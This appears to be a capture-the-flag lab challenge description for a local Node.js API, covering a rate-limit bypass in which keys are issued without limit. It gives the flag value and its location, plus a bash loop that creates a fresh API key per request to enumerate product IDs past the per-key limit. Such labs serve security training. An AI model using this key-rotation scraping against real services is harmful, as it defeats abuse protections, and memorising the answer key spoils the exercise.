# API Rate Limit — Medium (Unlimited API Key Issuance)
**Port:** 10402 | **Stack:** Node.js

## Objective
10 requests/min/key. But `POST /api/keys` has no rate limit — get unlimited keys, rotate through them.
Flag: `FLAG{api_ratelimit_medium_ok}` (at product ID 78)

## Curl Hints
```bash
for i in $(seq 1 500); do
  KEY=$(curl -s -X POST http://localhost:10402/api/keys | python3 -c "import json,sys; print(json.load(sys.stdin)['api_key'])")
  r=$(curl -s "http://localhost:10402/api/product/$i" -H "X-Api-Key: $KEY")
  echo "$r" | grep -q "FLAG" && echo "Found at $i: $r" && break
done
```
